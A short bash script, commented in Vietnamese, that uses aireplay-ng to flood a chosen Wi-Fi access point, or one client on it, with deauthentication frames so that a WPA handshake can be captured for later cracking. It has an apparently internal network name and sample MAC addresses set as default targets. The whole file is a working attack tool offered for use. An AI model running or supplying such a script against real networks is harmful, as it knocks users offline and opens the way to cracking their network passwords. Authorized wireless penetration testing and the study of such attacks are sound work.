#!/usr/bin/env bash
# Deauth AP (và optional client) để bắt handshake
# Usage: sudo ./deauth.sh [SSID|BSSID] [iface] [client_mac]
#   sudo ./deauth.sh C6-715 wlan0mon
#   sudo ./deauth.sh 28:C8:7C:8A:BF:F6 wlan0mon 36:C3:56:B4:02:39
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

ARG="${1:-KB-NOIBO}"
IFACE="${2:-wlan0mon}"
CLIENT="${3:-}"

if [[ $EUID -ne 0 ]]; then
  echo "Chạy: sudo $0 [SSID|BSSID] [iface] [client_mac]"
  exit 1
fi

if [[ "$ARG" =~ ^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}$ ]]; then
  BSSID="$ARG"
else
  SSID="$ARG"
  IFACE_MGMT="${IFACE/mon/}"
  [[ "$IFACE_MGMT" == "$IFACE" ]] && IFACE_MGMT="wlan0"
  target_resolve "$SSID" "$IFACE_MGMT" 2>/dev/null || {
    echo "[-] Không resolve được SSID — truyền BSSID trực tiếp:"
    echo "    sudo $0 28:C8:7C:8A:BF:F6 $IFACE"
    exit 1
  }
fi

if [[ -n "$CLIENT" ]]; then
  echo "[*] Deauth client $CLIENT @ AP $BSSID ..."
  aireplay-ng -0 10 -a "$BSSID" -c "$CLIENT" "$IFACE"
else
  echo "[*] Deauth broadcast @ AP $BSSID ..."
  aireplay-ng -0 10 -a "$BSSID" "$IFACE"
fi
